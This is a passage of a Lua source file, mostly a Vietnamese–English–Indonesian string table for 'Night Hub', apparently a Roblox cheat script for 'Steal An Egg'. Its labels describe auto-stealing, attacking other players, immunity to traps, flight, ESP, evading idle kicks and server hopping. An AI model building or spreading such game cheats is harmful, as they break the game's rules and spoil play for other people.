		"Ghost rod required (finish Ghost Dog quest)",
		"Butuh joran hantu (selesaikan misi Anjing Hantu)",
	},
	["Đang qua "] = { "Traveling to ", "Menuju " },
	[" để câu"] = { " to fish", " untuk memancing" },
	["Chưa qua được "] = { "Could not reach ", "Belum bisa mencapai " },
	[", thử lại sau"] = { "; retrying later", "; coba lagi nanti" },
	["Không thấy hồ câu ở "] = { "Fishing pond not found at ", "Kolam pancing tidak ditemukan di " },
	["Ra chỗ câu"] = { "Heading to fishing spot", "Menuju tempat memancing" },
	["Thả câu hụt"] = { "Cast failed", "Gagal melempar kail" },
	["Không có cá, thả lại"] = { "No fish; casting again", "Tidak ada ikan; melempar lagi" },
	["Cá cắn câu"] = { "Fish hooked", "Ikan tersangkut" },
	["Cá sổng: "] = { "Fish escaped: ", "Ikan lepas: " },
	["Câu được "] = { "Caught ", "Berhasil menangkap " },
	["Được chìa dinh thự!"] = { "Mansion key obtained!", "Kunci mansion didapat!" },
	["Chìa dinh thự chỉ câu được ở hang cống"] = {
		"Mansion key can only be fished in sewer cave",
		"Kunci mansion hanya bisa dipancing di gua selokan",
	},
	[" giây"] = { " seconds", " detik" },
	[" phút"] = { " minutes", " menit" },
	["%.1f giờ"] = { "%.1f hours", "%.1f jam" },
	["Tỉ lệ chìa %.1f%%/con · đã câu %d con ở hang cống"] = {
		"Key chance %.1f%%/fish · caught %d in sewer cave",
		"Peluang kunci %.1f%%/ikan · menangkap %d di gua selokan",
	},
	["Còn ~%d con nữa (~%s)"] = { "About %d more fish (~%s)", "Sekitar %d ikan lagi (~%s)" },
	["Còn ~"] = { "About ", "Sekitar " },
	[" con nữa"] = { " more fish", " ikan lagi" },
	["Đã có %.0f%% khả năng ra chìa tới giờ"] = {
		"Cumulative key chance so far: %.0f%%",
		"Peluang kumulatif kunci sejauh ini: %.0f%%",
	},
	["Không thấy cửa dinh thự"] = { "Mansion door not found", "Pintu mansion tidak ditemukan" },
	["Mở cửa dinh thự"] = { "Opening mansion door", "Membuka pintu mansion" },
	["Đã mở dinh thự"] = { "Mansion opened", "Mansion terbuka" },
	["Chưa mở được cửa, thử lại sau"] = {
		"Could not open door; retrying later",
		"Belum bisa membuka pintu; coba lagi nanti",
	},
	["Chờ pháo trống"] = { "Waiting for free cannon", "Menunggu meriam kosong" },
	["Phá rễ quấn pháo %s/%s"] = { "Breaking cannon roots %s/%s", "Menghancurkan akar meriam %s/%s" },
	["Bắn pháo phá khiên "] = { "Firing cannon at shield ", "Menembakkan meriam ke perisai " },
	["Phá dây leo"] = { "Breaking vines", "Menghancurkan sulur" },
	["Boss đã gục, nhặt quà"] = { "Boss defeated; collecting rewards", "Boss dikalahkan; mengambil hadiah" },
	["Đánh %s %s/%s"] = { "Attacking %s %s/%s", "Menyerang %s %s/%s" },
	["Vào đấu trường Bí Ngô"] = { "Entering Pumpkin arena", "Memasuki arena Labu" },
	["Đã nhận "] = { "Claimed ", "Mengambil " },
	[" mốc thông thạo"] = { " mastery milestones", " pencapaian mastery" },
	["Thông thạo: "] = { "Mastery: ", "Mastery: " },
	[" lần hạ boss"] = { " boss defeats", " boss dikalahkan" },
	["Ghouler xuất hiện, chưa có máy hút"] = {
		"Ghouler appeared; vacuum missing",
		"Ghouler muncul; belum punya penyedot",
	},
	["Hút Ghouler %s/%s"] = { "Vacuuming Ghouler %s/%s", "Menyedot Ghouler %s/%s" },
	["Cần vé tàu (xong nhiệm vụ Chó Ma)"] = {
		"Train ticket required (finish Ghost Dog quest)",
		"Butuh tiket kereta (selesaikan misi Anjing Hantu)",
	},
	["Đang lên Tàu Ma"] = { "Boarding Ghost Train", "Naik Kereta Hantu" },
	["lên tàu hụt"] = { "boarding failed", "gagal naik kereta" },
	["Chờ ma xuất hiện"] = { "Waiting for ghosts", "Menunggu hantu" },
	["Hút ma %s (%s/%s)"] = { "Vacuuming ghost %s (%s/%s)", "Menyedot hantu %s (%s/%s)" },
	["Ma nằm sát tường, chờ nó ra chỗ thoáng"] = {
		"Ghost near wall; waiting for open space",
		"Hantu dekat dinding; menunggu ruang terbuka",
	},
	["đã đổi linh hồn"] = { "souls exchanged", "jiwa ditukar" },
	["Nhặt máy hút ma"] = { "Collecting ghost vacuum", "Mengambil penyedot hantu" },
	["Ma sắp tới"] = { "Ghosts arriving soon", "Hantu segera datang" },
	["Tàu đang chạy: "] = { "Train moving: ", "Kereta berjalan: " },
	["Cần %s kẹo (%s)"] = { "Requires %s candy (%s)", "Membutuhkan %s permen (%s)" },
	["Đã mua đủ "] = { "Purchase target reached: ", "Target pembelian tercapai: " },
	["Mua hụt"] = { "Purchase failed", "Pembelian gagal" },
	["Kẹo ngô: "] = { "Candy corn: ", "Permen jagung: " },
	[" · Đang làm: "] = { " · Activity: ", " · Aktivitas: " },
	["rảnh"] = { "idle", "menganggur" },
	["Chiều không gian: chưa mở"] = { "Dimension: not open yet", "Dimensi: belum terbuka" },
	["Trong chiều không gian · %d trứng · %d mất · %d quái"] = {
		"In dimension · %d eggs · %d lost · %d monsters",
		"Dalam dimensi · %d telur · %d hilang · %d monster",
	},
	["Chiều không gian: sẵn sàng vào"] = { "Dimension: ready to enter", "Dimensi: siap masuk" },
	["Chiều không gian: cần 2.5M tốc độ"] = {
		"Dimension: requires 2.5M speed",
		"Dimensi: butuh kecepatan 2.5M",
	},
	["Đang đêm"] = { "Nighttime", "Malam hari" },
	["Đêm sau "] = { "Night in ", "Malam dalam " },
	["Đêm: ?"] = { "Night: ?", "Malam: ?" },
	["Trăng Máu"] = { "Blood Moon", "Bulan Darah" },
	[" còn "] = { " remaining ", " tersisa " },
	["Chó Ma: "] = { "Ghost Dog: ", "Anjing Hantu: " },
	[" · có vé tàu"] = { " · train ticket owned", " · punya tiket kereta" },
	["Tàu Ma: tới sau "] = { "Ghost Train: arrives in ", "Kereta Hantu: tiba dalam " },
	["Tàu Ma: đang đón khách, chạy sau "] = {
		"Ghost Train: boarding; departs in ",
		"Kereta Hantu: menerima penumpang; berangkat dalam ",
	},
	["Tàu Ma: "] = { "Ghost Train: ", "Kereta Hantu: " },
	["Bí Ngô Vương: "] = { "Pumpkin King: ", "Raja Labu: " },
	["Câu cá: "] = { "Fishing: ", "Memancing: " },
	["Dinh thự: "] = { "Mansion: ", "Mansion: " },
	["đã mở"] = { "opened", "terbuka" },
	["có chìa, chờ mở cửa"] = { "key owned; waiting to open door", "punya kunci; menunggu membuka pintu" },
	["đang câu chìa ("] = { "fishing for key (", "memancing kunci (" },
	["Săn quái"] = { "Hunt monsters", "Buru monster" },
	["Câu cá"] = { "Fishing", "Memancing" },
	["Chó Ma"] = { "Ghost Dog", "Anjing Hantu" },
	["Chìa dinh thự"] = { "Mansion key", "Kunci mansion" },
	["Giao trứng Halloween"] = { "Deliver Halloween eggs", "Antar telur Halloween" },
	["Trú đêm"] = { "Night shelter", "Berlindung saat malam" },
	["Quái Trăng Máu"] = { "Blood Moon monsters", "Monster Bulan Darah" },
	["Chờ trứng"] = { "Wait for eggs", "Tunggu telur" },
	["Cổng Halloween"] = { "Halloween portal", "Portal Halloween" },
	["Tàu Ma trạng thái"] = { "Ghost Train status", "Status Kereta Hantu" },
	["Mua trứng Halloween"] = { "Buy Halloween eggs", "Beli telur Halloween" },
	["Thông thạo Bí Ngô"] = { "Pumpkin Mastery", "Mastery Labu" },
	["Quà Bí Ngô"] = { "Pumpkin rewards", "Hadiah Labu" },
	["Khiên Bí Ngô"] = { "Pumpkin shield", "Perisai Labu" },
	["► "] = { "► ", "► " },
	[" · $"] = { " · $", " · $" },
	["/s · "] = { "/s · ", "/dtk · " },
	[" · rơi"] = { " · dropped", " · jatuh" },
	[" · cầm trứng Halloween"] = { " · carrying Halloween egg", " · membawa telur Halloween" },
	[" · đang ngã"] = { " · knocked down", " · terjatuh" },
	[" · cầm gậy"] = { " · holding bat", " · membawa pemukul" },
	["Tốc độ "] = { "Speed ", "Kecepatan " },
	[" · đuổi kịp bạn"] = { " · can catch you", " · bisa mengejar kamu" },
	["Bảo vệ · "] = { "Guard · ", "Penjaga · " },
	["Bẫy của bạn"] = { "Your trap", "Jebakan kamu" },
	["Bẫy · "] = { "Trap · ", "Jebakan · " },
	["Nhà bạn · "] = { "Your plot · ", "Lahan kamu · " },
	["Nhà · "] = { "Plot · ", "Lahan · " },
	["nhà"] = { "home", "rumah" },
	["máy chạy"] = { "treadmill", "treadmill" },
	["vạch kẻ"] = { "boundary", "garis batas" },
	["Gậy: đánh "] = { "Bat: attacking ", "Pemukul: menyerang " },
	["điểm đến"] = { "destination", "tujuan" },
	["Chưa tìm thấy "] = { "Not found yet: ", "Belum ditemukan: " },
	["Đang tới "] = { "Heading to ", "Menuju " },
	["Không tới được "] = { "Could not reach ", "Tidak dapat mencapai " },
	["Đã tới "] = { "Reached ", "Sampai di " },
	["Tối ưu"] = { "Optimization", "Optimasi" },
	["Đã giảm đồ hoạ, vào lại server để hoàn tác"] = {
		"Graphics reduced; rejoin to undo",
		"Grafis dikurangi; masuk ulang untuk memulihkan",
	},
	["Tiền: $"] = { "Money: $", "Uang: $" },
	["Thu nhập: $"] = { "Income: $", "Pendapatan: $" },
	["Đã giao: "] = { "Delivered: ", "Diantar: " },
	[" · Mất: "] = { " · Lost: ", " · Hilang: " },
	["Tiền/giờ ước tính: $"] = { "Estimated money/hour: $", "Perkiraan uang/jam: $" },
	["Thời gian chạy: "] = { "Running time: ", "Waktu berjalan: " },
	[" · Ping: "] = { " · Ping: ", " · Ping: " },
	["Không lấy được danh sách server"] = {
		"Could not fetch server list",
		"Tidak dapat mengambil daftar server",
	},
	["Server này đã gần ít người nhất"] = {
		"This server is already among the least populated",
		"Server ini sudah termasuk paling sepi",
	},
	[" người"] = { " players", " pemain" },
	["Đang tìm server..."] = { "Finding server...", "Mencari server..." },
	["Vào lại server này"] = { "Rejoining this server", "Masuk ulang server ini" },
	["Vào lại"] = { "Rejoin", "Masuk ulang" },
	["JobId không hợp lệ"] = { "Invalid JobId", "JobId tidak valid" },
	["Vào server theo JobId"] = { "Joining server by JobId", "Masuk server melalui JobId" },
	["Đã sao chép JobId"] = { "JobId copied", "JobId disalin" },
	["Teleport lỗi: "] = { "Teleport error: ", "Kesalahan teleportasi: " },
	["Lỗi, thử lại lần "] = { "Error; retry attempt ", "Kesalahan; percobaan ulang " },
	["Night Hub: IP của bạn đã bị chặn dùng script.\nLý do: "] = {
		"Night Hub: your IP is blocked from using this script.\nReason: ",
		"Night Hub: IP kamu diblokir dari penggunaan script ini.\nAlasan: ",
	},
	["Night Hub cảnh báo"] = { "Night Hub warning", "Peringatan Night Hub" },
	["Bị ngắt: "] = { "Disconnected: ", "Terputus: " },
	["Game tự chuyển server"] = { "Game switched servers automatically", "Game mengganti server otomatis" },
	["game tự chuyển"] = { "game switched servers", "game mengganti server" },
	["Người chơi: "] = { "Players: ", "Pemain: " },
	[" ms · FPS: "] = { " ms · FPS: ", " ms · FPS: " },
	["…"] = { "…", "…" },
	["Night Hub · Steal An Egg · "] = { "Night Hub · Steal An Egg · ", "Night Hub · Steal An Egg · " },
	["Webhook lỗi "] = { "Webhook error ", "Kesalahan webhook " },
	["Gửi thất bại ("] = { "Send failed (", "Gagal mengirim (" },
	["lỗi"] = { "error", "kesalahan" },
	["Link webhook không hợp lệ"] = { "Invalid webhook URL", "URL webhook tidak valid" },
	["Executor không hỗ trợ gửi webhook"] = {
		"Executor does not support sending webhooks",
		"Executor tidak mendukung pengiriman webhook",
	},
	["Night Hub đã kết nối"] = { "Night Hub connected", "Night Hub terhubung" },
	["Webhook hoạt động."] = { "Webhook is working.", "Webhook berfungsi." },
	["Đang gửi tin thử"] = { "Sending test message", "Mengirim pesan uji coba" },
	["Đã giao trứng"] = { "Egg delivered", "Telur berhasil diantar" },
	["Đã giao phiên này: "] = { "Delivered this session: ", "Diantar sesi ini: " },
	["Trứng hiếm xuất hiện"] = { "Rare egg appeared", "Telur langka muncul" },
	["Tổng kết "] = { "Summary ", "Ringkasan " },
	["Vào lại server để hoàn tác"] = { "Rejoin server to undo", "Masuk ulang server untuk memulihkan" },
	["Tự lấy trứng ngon và mang về"] = {
		"Automatically take valuable eggs home",
		"Otomatis bawa pulang telur berharga",
	},
	["Đặt, ấp, bán, nâng cấp, nhận thưởng"] = {
		"Place, hatch, sell, upgrade and claim rewards",
		"Tempatkan, tetaskan, jual, tingkatkan, ambil hadiah",
	},
	["Tự làm sự kiện đang mở"] = { "Automatically complete active events", "Otomatis jalankan event aktif" },
	["Farm mọi hoạt động Halloween"] = { "Farm every Halloween activity", "Farm semua aktivitas Halloween" },
	["Tắt mọi chế độ"] = { "Disable all modes", "Nonaktifkan semua mode" },
	["Lấy trứng tốt nhất và mang về"] = {
		"Take the best egg and bring it home",
		"Ambil telur terbaik dan bawa pulang",
	},
	["Tiền/s · Độ hiếm · Gần nhất · Lời mỗi chuyến"] = {
		"Money/s · Rarity · Nearest · Profit per trip",
		"Uang/dtk · Kelangkaan · Terdekat · Untung per perjalanan",
	},
	["Bỏ trứng kiếm ít hơn"] = { "Skip eggs that earn less", "Lewati telur dengan pendapatan lebih rendah" },
	["Để trống = mọi khu"] = { "Empty = all zones", "Kosong = semua zona" },
	["Để trống = mọi độ hiếm"] = { "Empty = all rarities", "Kosong = semua kelangkaan" },
	["Để trống = mọi loài"] = { "Empty = all species", "Kosong = semua spesies" },
	["Để trống = mọi trứng · None = không đột biến"] = {
		"Empty = all eggs · None = no mutation",
		"Kosong = semua telur · None = tanpa mutasi",
	},
	["Lấy trước loài chưa có trong sổ"] = {
		"Prioritize species missing from your index",
		"Utamakan spesies yang belum ada di indeks",
	},
	["Nhanh nhất, giao được mọi khu"] = {
		"Fastest delivery across all zones",
		"Pengantaran tercepat di semua zona",
	},
	["Dùng khi tắt Về nhanh"] = { "Used when Fast return is off", "Dipakai saat Kembali cepat dimatikan" },
	["Ưu tiên trứng người khác làm rơi"] = {
		"Prioritize eggs dropped by other players",
		"Utamakan telur jatuh dari pemain lain",
	},
	["Bỏ khu mà lính đuổi kịp bạn"] = {
		"Skip zones where guards can catch you",
		"Lewati zona dengan penjaga yang bisa mengejar kamu",
	},
	["Bỏ trứng người khác sắp lấy"] = {
		"Skip eggs another player is about to take",
		"Lewati telur yang akan diambil pemain lain",
	},
	["Bẫy không giữ được bạn"] = { "Traps cannot hold you", "Jebakan tidak dapat menahan kamu" },
	["Đủ 115 trứng thì ngừng"] = { "Stop at 115 eggs", "Berhenti pada 115 telur" },
	["Hết trứng thì chờ trứng mới"] = {
		"Wait for new eggs when none remain",
		"Tunggu telur baru saat telur habis",
	},
	["Đánh người mang trứng ngon hơn"] = {
		"Attack players carrying better eggs",
		"Serang pemain yang membawa telur lebih baik",
	},
	["Hết trứng thì lên máy chạy"] = {
		"Use treadmill when eggs run out",
		"Gunakan treadmill saat telur habis",
	},
	["Chạy máy mỗi khi rảnh"] = { "Use treadmill whenever idle", "Gunakan treadmill setiap menganggur" },
	["Đang đọc bản đồ..."] = { "Reading map...", "Membaca peta..." },
	["Đã giao 0 · Mất 0"] = { "Delivered 0 · Lost 0", "Diantar 0 · Hilang 0" },
	["Thử lại trứng đã bỏ qua"] = { "Retry previously skipped eggs", "Coba lagi telur yang dilewati" },
	["Đặt trứng tốt nhất khi còn chỗ"] = {
		"Place best eggs when space is available",
		"Tempatkan telur terbaik jika ada ruang",
	},
	["Số lần cướp · 0 = đặt ngay"] = {
		"Steal count · 0 = place immediately",
		"Jumlah pencurian · 0 = tempatkan langsung",
	},
	["Nở trứng đã chín trên nhà"] = { "Hatch ready eggs on your plot", "Tetaskan telur siap di lahan" },
	["Thấp hơn thì để yên"] = { "Leave lower rarities alone", "Biarkan kelangkaan yang lebih rendah" },
	["Dùng lên trứng giá trị nhất"] = { "Use on the most valuable egg", "Gunakan pada telur paling berharga" },
	["Luôn mang đội kiếm nhiều nhất"] = {
		"Always equip your highest-earning team",
		"Selalu pakai tim berpenghasilan tertinggi",
	},
	["Khóa thú quý khỏi bán và ghép"] = {
		"Protect valuable pets from sale and fusion",
		"Lindungi pet berharga dari penjualan dan penggabungan",
	},
	["Bỏ qua thú yêu thích, đang mặc, đột biến, Halloween"] = {
		"Skip favorite, equipped, mutated and Halloween pets",
		"Lewati pet favorit, terpakai, mutasi dan Halloween",
	},
	["Sẽ bán 0 thú, 0 trứng"] = { "Will sell 0 pets, 0 eggs", "Akan menjual 0 pet, 0 telur" },
	["Bán theo luật bên dưới"] = { "Sell according to the rules below", "Jual sesuai aturan di bawah" },
	["Bán thú yếu, giữ thú được bảo vệ"] = {
		"Sell weak pets; keep protected pets",
		"Jual pet lemah; simpan pet dilindungi",
	},
	["Bán trứng không cần đặt"] = {
		"Sell eggs not needed for placement",
		"Jual telur yang tidak perlu ditempatkan",
	},
	["Hết kẹt vì đầy túi trứng"] = {
		"Avoid getting stuck with a full egg bag",
		"Hindari terhenti akibat tas telur penuh",
	},
	["Bấm hai lần để xác nhận"] = { "Click twice to confirm", "Klik dua kali untuk konfirmasi" },
	["Server tự bán, không cần hub chạy"] = {
		"Server sells automatically, even without the hub",
		"Server menjual otomatis tanpa hub berjalan",
	},
	["Chưa chọn bậc nào"] = { "No tiers selected", "Belum ada tingkat dipilih" },
	["Theo tiền/giây"] = { "Ranked by money per second", "Diurutkan berdasarkan uang per detik" },
	["Không bán, không ghép"] = { "Never sell or fuse", "Jangan jual atau gabungkan" },
	["Không bán thứ kiếm từ mức này"] = {
		"Keep items earning at least this amount",
		"Simpan item yang menghasilkan minimal jumlah ini",
	},
	["Không tiêu dưới mức này"] = {
		"Do not spend below this reserve",
		"Jangan gunakan uang di bawah cadangan ini",
	},
	["Thêm chỗ đặt trứng"] = { "Add more egg slots", "Tambah tempat telur" },
	["Nâng tới cấp đã chọn"] = { "Upgrade to selected level", "Tingkatkan ke level pilihan" },
	["Cần đã vào nhóm game"] = { "Requires membership in the game group", "Harus bergabung dengan grup game" },
	["Mua lại khi hết hiệu lực"] = { "Repurchase when the effect expires", "Beli lagi saat efek habis" },
	["Tiền x2 · Tốc độ x1.25 · Máy chạy x2 · Thuốc"] = {
		"Money x2 · Speed x1.25 · Treadmill x2 · Potions",
		"Uang x2 · Kecepatan x1.25 · Treadmill x2 · Ramuan",
	},
	["Tham gia sự kiện đang mở"] = { "Join active events", "Ikuti event aktif" },
	["Tự vào và chạy hết đường"] = {
		"Automatically join and finish the track",
		"Otomatis masuk dan selesaikan lintasan",
	},
	["Cao quá dễ lỗi vòng"] = {
		"Too high may cause lap errors",
		"Terlalu tinggi dapat menyebabkan kesalahan putaran",
	},
	["Tự vào khi mở cổng"] = { "Enter automatically when the gate opens", "Masuk otomatis saat gerbang terbuka" },
	["Không bị bắt lúc đèn đỏ"] = {
		"Avoid getting caught on red light",
		"Hindari tertangkap saat lampu merah",
	},
	["Giành và giữ trứng admin"] = { "Capture and hold the admin egg", "Rebut dan pertahankan telur admin" },
	["Nơi xa nhất khi giữ trứng"] = { "Farthest area while holding the egg", "Area terjauh saat memegang telur" },
	["Giành trứng T-Rex về nhà"] = { "Bring the T-Rex egg home", "Bawa telur T-Rex pulang" },
	["Bật một tùy chọn lab để xem công thức"] = {
		"Enable a lab option to view the recipe",
		"Aktifkan opsi lab untuk melihat resep",
	},
	["Đổi 3 trứng lấy trứng lab"] = { "Exchange 3 eggs for a lab egg", "Tukar 3 telur dengan telur lab" },
	["Dùng lượt đổi miễn phí"] = { "Use the free reroll", "Gunakan pergantian gratis" },
	["Ưu tiên trứng còn thiếu"] = { "Prioritize missing eggs", "Utamakan telur yang kurang" },
	["Chỉ bắt loại đã chọn"] = { "Catch only selected types", "Tangkap hanya jenis pilihan" },
	["Nhặt pha lê khi Bloom"] = { "Collect crystals during Bloom", "Ambil kristal selama Bloom" },
	["Đột biến trứng bằng pha lê"] = { "Mutate eggs using crystals", "Mutasikan telur dengan kristal" },
	["Tăng tỉ lệ đặc biệt"] = { "Increase special mutation chance", "Tingkatkan peluang mutasi khusus" },
	["Làm mọi hoạt động theo ưu tiên"] = {
		"Complete activities in priority order",
		"Jalankan aktivitas sesuai prioritas",
	},
	["Mang trứng về vùng an toàn"] = { "Bring eggs to the safe zone", "Bawa telur ke zona aman" },
	["Lấy trước, kể cả vùng 3"] = { "Prioritize it, including in zone 3", "Utamakan, termasuk di zona 3" },
	["Ít bị mất trứng hơn"] = { "Reduce the chance of losing eggs", "Kurangi kemungkinan kehilangan telur" },
	["Cao = nhanh, dễ mất trứng"] = {
		"Higher = faster, but more egg loss",
		"Lebih tinggi = cepat, tetapi lebih mudah kehilangan telur",
	},
	["Thấp = an toàn hơn"] = { "Lower = safer", "Lebih rendah = lebih aman" },
	["Dùng khi không về nhanh"] = {
		"Used when fast return is disabled",
		"Dipakai saat kembali cepat dinonaktifkan",
	},
	["Lấy trước khi trứng mọc"] = { "Get ready before eggs spawn", "Bersiap sebelum telur muncul" },
	["Dùng kẹo ngô"] = { "Spend candy corn", "Gunakan permen jagung" },
	["Mua đủ số này thì dừng · 0 = không giới hạn"] = {
		"Stop after this many purchases · 0 = unlimited",
		"Berhenti setelah jumlah ini · 0 = tanpa batas",
	},
	["Lấy kẹo ngô (cần gậy)"] = { "Collect candy corn (bat required)", "Ambil permen jagung (butuh pemukul)" },
	["Ưu tiên quái sắp chết"] = { "Prioritize nearly defeated monsters", "Utamakan monster yang hampir mati" },
	["Bắt và nộp bí ngô"] = { "Catch and submit pumpkins", "Tangkap dan serahkan labu" },
	["Đánh boss và nhặt quà"] = { "Fight boss and collect rewards", "Lawan boss dan ambil hadiah" },
	["Tự hút Ghouler khi xuất hiện"] = { "Vacuum Ghouler when it appears", "Sedot Ghouler saat muncul" },
	["Lấy vé tàu"] = { "Obtain a train ticket", "Dapatkan tiket kereta" },
	["Mở cổng dinh thự"] = { "Unlock the mansion gate", "Buka gerbang mansion" },
	["Lên tàu, bắt ma rồi về"] = {
		"Board train, catch ghosts and return",
		"Naik kereta, tangkap hantu lalu kembali",
	},
	["Về thế giới chính khi xong"] = {
		"Return to main world when finished",
		"Kembali ke dunia utama setelah selesai",
	},
	["Theo bộ lọc, mục tiêu tô vàng"] = {
		"Uses filters; target highlighted yellow",
		"Sesuai filter; target ditandai kuning",
	},
	["Tên, khoảng cách, trứng đang cầm"] = {
		"Name, distance and carried egg",
		"Nama, jarak dan telur yang dibawa",
	},
	["Đỏ = đuổi kịp bạn"] = { "Red = can catch you", "Merah = bisa mengejar kamu" },
	["Chủ nhà và thu nhập"] = { "Plot owner and income", "Pemilik lahan dan pendapatan" },
	["Màu theo vùng"] = { "Colored by zone", "Warna berdasarkan zona" },
	["Góc phải màn hình"] = { "Top-right corner of screen", "Sudut kanan atas layar" },
	["Hạ đồ hoạ, tắt hiệu ứng"] = {
		"Lower graphics and disable effects",
		"Turunkan grafis dan matikan efek",
	},
	["Trên nhà"] = { "On plots", "Di lahan" },
	["Màn hình đen, nhẹ máy"] = {
		"Black screen; lower resource use",
		"Layar hitam; penggunaan daya lebih ringan",
	},
	["Chỉ ở khu trứng · Space lên, Ctrl xuống"] = {
		"Egg area only · Space up, Ctrl down",
		"Hanya area telur · Space naik, Ctrl turun",
	},
	["Tự về tốc độ gốc khi hub di chuyển"] = {
		"Restore original speed while hub is moving",
		"Pulihkan kecepatan awal saat hub bergerak",
	},
	["Đứng dậy ngay khi bị hất"] = {
		"Stand up immediately after knockback",
		"Langsung berdiri setelah terpental",
	},
	["Tránh xa người cầm gậy"] = { "Stay away from players with bats", "Jauhi pemain yang membawa pemukul" },
	["Bỏ qua khi cầm trứng"] = { "Skip while carrying an egg", "Lewati saat membawa telur" },
	["Không bị kick hay đẩy sang server khác khi treo máy"] = {
		"Avoid idle kicks and automatic server transfers",
		"Hindari kick AFK dan perpindahan server otomatis",
	},
	["Khi bị kick"] = { "When kicked", "Saat dikeluarkan" },
	["Sau khi đổi server"] = { "After switching servers", "Setelah berganti server" },
	["Độ hiếm trứng đã giao"] = { "Rarity of delivered eggs", "Kelangkaan telur yang diantar" },
	["Khi trứng hiếm xuất hiện"] = { "When a rare egg appears", "Saat telur langka muncul" },
	["Tiền, thu nhập, đã giao, thời gian"] = {
		"Money, income, deliveries and time",
		"Uang, pendapatan, pengantaran dan waktu",
	},
	["Cấu hình hỏng, dùng mặc định (bản cũ lưu .bad)"] = {
		"Config corrupted; using defaults (backup saved as .bad)",
		"Konfigurasi rusak; memakai bawaan (cadangan disimpan sebagai .bad)",
	},
	["[Night Hub] không tải được giao diện"] = {
		"[Night Hub] could not load interface",
		"[Night Hub] tidak dapat memuat antarmuka",
	},
	["  ·  "] = { "  ·  ", "  ·  " },
	["\nLỗi gần nhất: "] = { "\nLatest error: ", "\nKesalahan terakhir: " },
	["Tỉ lệ thành công: %d%% (%d/%d)"] = { "Success rate: %d%% (%d/%d)", "Tingkat keberhasilan: %d%% (%d/%d)" },
	["Tỉ lệ thành công: -"] = { "Success rate: -", "Tingkat keberhasilan: -" },
	["Đã tải xong"] = { "Loaded successfully", "Berhasil dimuat" },
	["Đã mở khóa Bowl Guitar"] = { "Bowl Guitar unlocked", "Bowl Guitar terbuka" },
	["Sự kiện đã bắt đầu"] = { "Event started", "Event dimulai" },
	["Sự kiện chưa được tải"] = { "Event content is not loaded", "Konten event belum dimuat" },
	["Bắt đầu sau "] = { "Starts in ", "Mulai dalam " },
	["Chờ server bật sự kiện"] = {
		"Waiting for the server to start the event",
		"Menunggu server memulai event",
	},
	["%s • %d:%02d\nGuitar %d / %d • %s"] = {
		"%s • %d:%02d\nGuitar %d / %d • %s",
		"%s • %d:%02d\nGitar %d / %d • %s",
	},
	["đã mở khóa"] = { "unlocked", "terbuka" },
	["đang chơi"] = { "playing", "sedang bermain" },
	["\nCheer "] = { "\nCheer ", "\nSorakan " },
	["Tự chơi concert"] = { "Auto-play concert", "Mainkan concert otomatis" },
	["Hoàn thành guitar và phần cheer"] = {
		"Complete the guitar and cheer sections",
		"Selesaikan bagian gitar dan sorakan",
	},
	["Đã giao %d · Mất %d"] = { "Delivered %d · Lost %d", "Diantar %d · Hilang %d" },
	["%.1f trứng/giờ · +%s/s mỗi giờ"] = {
		"%.1f eggs/hour · +%s/s per hour",
		"%.1f telur/jam · +%s/dtk per jam",
	},
	["Túi trứng %d/%d"] = { "Egg bag %d/%d", "Tas telur %d/%d" },
	["Tiền $%s · $%s/s · Tốc độ %s"] = {
		"Money $%s · $%s/s · Speed %s",
		"Uang $%s · $%s/dtk · Kecepatan %s",
	},
	["Nhà cấp %s · Máy chạy cấp %s · Vệt %s"] = {
		"Plot level %s · Treadmill level %s · Trail %s",
		"Level lahan %s · Level treadmill %s · Trail %s",
	},
	["Boss Mastery %s · Token %s · May mắn x%s"] = {
		"Boss Mastery %s · Tokens %s · Luck x%s",
		"Boss Mastery %s · Token %s · Keberuntungan x%s",
	},
	["Đặt %d · Nở %d · Bán %d · Ghép %d · Đột biến %d · Nâng %d"] = {
		"Placed %d · Hatched %d · Sold %d · Fused %d · Mutated %d · Upgraded %d",
		"Ditempatkan %d · Menetas %d · Terjual %d · Digabung %d · Mutasi %d · Ditingkatkan %d",
	},
	["Đã đặt %d/%d · Chờ đặt %d · Sẵn nở %d · Túi %d/%d"] = {
		"Placed %d/%d · Pending %d · Ready to hatch %d · Bag %d/%d",
		"Ditempatkan %d/%d · Menunggu %d · Siap menetas %d · Tas %d/%d",
	},
	["%s"] = { "%s", "%s" },
	["Đang chờ: "] = { "Waiting: ", "Menunggu: " },
	["Bảo hiểm %d/%d • đã đổi %d"] = { "Pity %d/%d • exchanged %d", "Jaminan %d/%d • ditukar %d" },
	["Còn thiếu: "] = { "Missing: ", "Kurang: " },
	["Nâng cấp / tinh chất cần mở Cây phép (nhiệm vụ Wisp)"] = {
		"Upgrades / essence require Magic Tree (Wisp quests)",
		"Peningkatan / esensi membutuhkan Pohon Ajaib (misi Wisp)",
	},
	["Máy: "] = { "Machine: ", "Mesin: " },
	["Bướm đang nở"] = { "Butterflies emerging", "Kupu-kupu bermunculan" },
	["Đợt bướm tiếp theo sau khoảng %d:%02d"] = {
		"Next butterfly wave in about %d:%02d",
		"Gelombang kupu-kupu berikutnya sekitar %d:%02d",
	},
	["Great Bloom đang bị game tắt"] = { "Great Bloom disabled by game", "Great Bloom dinonaktifkan oleh game" },
	["Great Bloom đang diễn ra"] = { "Great Bloom active", "Great Bloom berlangsung" },
	["Chưa tới Great Bloom"] = { "Great Bloom not active yet", "Great Bloom belum dimulai" },
	["Trộm trứng hợp nhiệm vụ sẽ được tính"] = {
		"Stealing matching eggs counts toward the quest",
		"Mencuri telur yang cocok dihitung untuk misi",
	},
	["Cần ghép một thú Enchanted Forest"] = { "Fuse an Enchanted Forest pet", "Gabungkan pet Enchanted Forest" },
	["Night Hub: IP của bạn đã bị chặn dùng script."] = {
		"Night Hub: your IP is blocked from using this script.",
		"Night Hub: IP kamu diblokir dari penggunaan script ini.",
	},
	["Lý do: "] = { "Reason: ", "Alasan: " },
	["Lỗi gần nhất: "] = { "Latest error: ", "Kesalahan terakhir: " },
	["%s • %d:%02d"] = { "%s • %d:%02d", "%s • %d:%02d" },
	["Guitar %d / %d • %s"] = { "Guitar %d / %d • %s", "Gitar %d / %d • %s" },
	["Cheer "] = { "Cheer ", "Sorakan " },
}

for k, v in pairs(tbl25.Locale.Extra) do
	tbl25.Locale.Words[k] = v
end

tbl25.Locale.Prepare()
tbl25.Elements = {}

tbl25.Bind = function(arg)
	return function(arg2)
		tbl[arg] = arg2

		if arg2 == false and tbl2.Job and tbl2.JobKeys and tbl2.JobKeys[arg] == tbl2.Job then
			tbl7.Cancel()
		end

		local v = tbl25.After[arg]

		if v then
			v(arg2)
		end
	end
end

tbl25.After = tbl25.After

